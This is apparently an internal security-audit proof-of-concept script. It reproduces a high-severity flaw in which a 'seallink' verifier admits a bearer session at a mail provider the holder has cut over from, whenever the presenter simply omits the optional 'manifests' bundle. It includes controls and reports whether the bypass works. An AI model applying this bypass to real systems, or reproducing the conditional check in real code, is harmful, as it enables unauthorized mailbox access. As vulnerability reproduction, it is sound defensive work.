#!/usr/bin/env python3
"""
SESS-01 (HIGH) - Bearer session survives provider cut-over when the presenter omits `manifests`.

Spec (SPEC-06 §5 item 2, SL-GRNT-013): on EVERY bearer use the executor MUST
"Re-verify `executor_ref` (including holder's confirmed `manifest.providers[]` for provider
cut-over!) and `mailbox:` provider binding against `executor_cfg`".
SPEC-06 §1.3: a concrete `executor` "does NOT waive holder provider binding on `mailbox:`
targets ... refusing `SERVICE_PROVIDER_UNBOUND` if missing or mismatched".

Code (tools/seallink_verifier.py, verify_bearer_session):
    elif isinstance(executor_cfg, dict) and "executor" in gp:
        ...
        if presented_manifests is not None and root_nrec is not None and act_meta.get("target_authority") == "mailbox_owner":
            t_err_bs = self._check_target_authority(...)
The `mailbox:` provider-binding recheck only runs when the (presenter-supplied, optional)
`manifests` bundle member is present. Omitting it skips the check entirely - even when the
verifier's own content store already holds the holder's new confirmed manifest.

Scenario: alice grants `mail/read` on `mailbox:id/alice:work` to an agent with concrete executor
`id/mail-host-a`. The agent opens a bearer session. alice then cuts over to `id/mail-host-b`
(confirmed name update pinning a new manifest). At the OLD provider:
  - signed invocation                      -> SERVICE_PROVIDER_UNBOUND   (correct, control)
  - bearer use presenting the new manifest -> SERVICE_PROVIDER_UNBOUND   (correct, control)
  - bearer use with `manifests` omitted    -> ADMIT                      (VULNERABLE)

Exit 0 iff the vulnerability reproduces.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "tools"))

import build_refusal_matrix as brm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

H = brm._h32


def main() -> int:
    fx = brm._base_invocation_fixture()
    K = fx["_keys"]
    g_env = fx["bundle"]["grants"][0]
    gid = sl.object_id(g_env["payload"])
    iss_txid = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    now = fx["chain"]["now"]
    assert "executor" in g_env["payload"] and g_env["payload"]["executor"]["name"] == "id/mail-host-a"

    V = sv.Tier1Verifier(enabled_modules=["core", "bearer-sessions"])
    J = sv.FencedJournal.from_dict({"journal_id": H("poc-sess-01-journal")})

    # --- open a bearer session at id/mail-host-a (old provider) -------------------------------
    sp = {
        "executor": {"key": K["host_rcpt"]["xonly"], "name": "id/mail-host-a"},
        "exp": now + 600,
        "genesis": brm.GENESIS_MAIN,
        "iat": now - 5,
        "network": "main",
        "nonce": H("poc-sess-01-open-nonce"),
        "op": "open",
        "proof_path": [{"grant_id": gid, "issuance_txid": iss_txid}],
        "quotas": [],
        "slot_binding": "tls-slot-1",
        "type": "seallink-session-open/1",
    }
    r_open = V.verify_session_open(
        sl.sign_envelope(sp, [K["agent_req"]["sk"]]), fx["bundle"], sv.ChainView(copy.deepcopy(fx["chain"])), J, fx["executor_cfg"]
    )
    print(f"[setup] session open at old provider              : {r_open.verdict} {r_open.refusal_code}")
    if r_open.verdict != "ADMIT":
        print("FIXTURE ERROR: session open did not admit")
        return 2
    tok = r_open.details["bearer_token"]

    def use(chain: dict, manifests):
        res = V.verify_bearer_session(
            tok,
            "tls-slot-1",
            sv.ChainView(copy.deepcopy(chain)),
            J,
            grant_env=g_env,
            presented_manifests=manifests,
            action="mail/read",
            target="mailbox:id/alice:work",
            arguments={"folder": "Invoices", "message_id": "m1"},
            actual_message_meta={"folder": "Invoices"},
            executor_cfg=fx["executor_cfg"],
        )
        return res.verdict, res.refusal_code

    # --- POSITIVE CONTROL: before cut-over the session works with the pinned manifest ----------
    pos = use(fx["chain"], fx["bundle"]["manifests"])
    print(f"[positive control] use before cut-over (manifests)  : {pos}")

    # --- holder cuts over to id/mail-host-b: confirmed NAME_UPDATE pins manifest seq 2 ----------
    hb = brm._kp("poc-sess-01-mail-host-b-owner")
    man2 = copy.deepcopy(fx["_alice_man"])
    man2["seq"] = 2
    man2["providers"][0]["provider"] = {
        "name": "id/mail-host-b",
        "owner_policy": {"kind": "key", "pk": hb["comp"]},
        "registration": {"txid": H("poc-sess-01-host-b-reg"), "vout": 0},
    }
    h2 = sl.content_addr(man2)
    val1 = {"link": {"grant": K["alice_gr"]["xonly"]}, "m": {"h": sl.content_addr(fx["_alice_man"]), "s": 1}}
    val2 = {"link": {"grant": K["alice_gr"]["xonly"]}, "m": {"h": h2, "s": 2}}
    ch2 = copy.deepcopy(fx["chain"])
    ch2["names"]["id/alice"] = sv.make_name_history(
        "id/alice",
        fx["_alice_reg"],
        fx["_alice_owner_pol"],
        val1,
        first_height=748000,
        update_height=749000,
        extra_updates=[{"txid": H("poc-sess-01-cutover-update"), "confirmed_height": 750012, "value": val2}],
    )
    ch2["manifests"][h2] = man2  # the verifier's OWN content store already has the new confirmed manifest
    brm.sync_chain_tip(ch2, 750020, H("poc-sess-01-tip-750020"))

    # --- NEGATIVE CONTROL 1: signed invocation at the old provider after cut-over ---------------
    b_no_man = {k: v for k, v in fx["bundle"].items() if k != "manifests"}
    r_inv = V.verify_invocation(
        fx["invocation"],
        b_no_man,
        sv.ChainView(copy.deepcopy(ch2)),
        sv.FencedJournal.from_dict({"journal_id": H("poc-sess-01-inv-journal")}),
        fx["executor_cfg"],
        actual_message_meta={"folder": "Invoices"},
    )
    neg_inv = (r_inv.verdict, r_inv.refusal_code)
    print(f"[negative control] signed invocation after cut-over : {neg_inv}")

    # --- NEGATIVE CONTROL 2: bearer use presenting the holder's new manifest ---------------------
    neg_bs = use(ch2, {h2: man2})
    print(f"[negative control] bearer use, new manifest shown   : {neg_bs}")
    neg_bs_empty = use(ch2, {})
    print(f"[negative control] bearer use, manifests = {{}}       : {neg_bs_empty}")

    # --- ATTACK: identical bearer use, `manifests` simply omitted ------------------------------
    n_before = len(J.entries)
    atk = use(ch2, None)
    print(f"[ATTACK] bearer use after cut-over, manifests omitted: {atk}")
    print("         spec-expected: REFUSE SERVICE_PROVIDER_UNBOUND (SPEC-06 §5.2 / §1.3, SL-GRNT-013, SL-SERV-001)")

    controls_ok = (
        pos == ("ADMIT", None)
        and neg_inv == ("REFUSE", "SERVICE_PROVIDER_UNBOUND")
        and neg_bs == ("REFUSE", "SERVICE_PROVIDER_UNBOUND")
        and neg_bs_empty == ("REFUSE", "SERVICE_PROVIDER_UNBOUND")
    )
    if not controls_ok:
        print("RESULT: controls did not behave as expected - inconclusive")
        return 2
    if atk == ("ADMIT", None):
        print(f"RESULT: VULNERABLE - old (un-pinned) provider admitted the bearer request (journal entries {n_before}->{len(J.entries)})")
        return 0
    print("RESULT: not reproduced (verifier refused)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
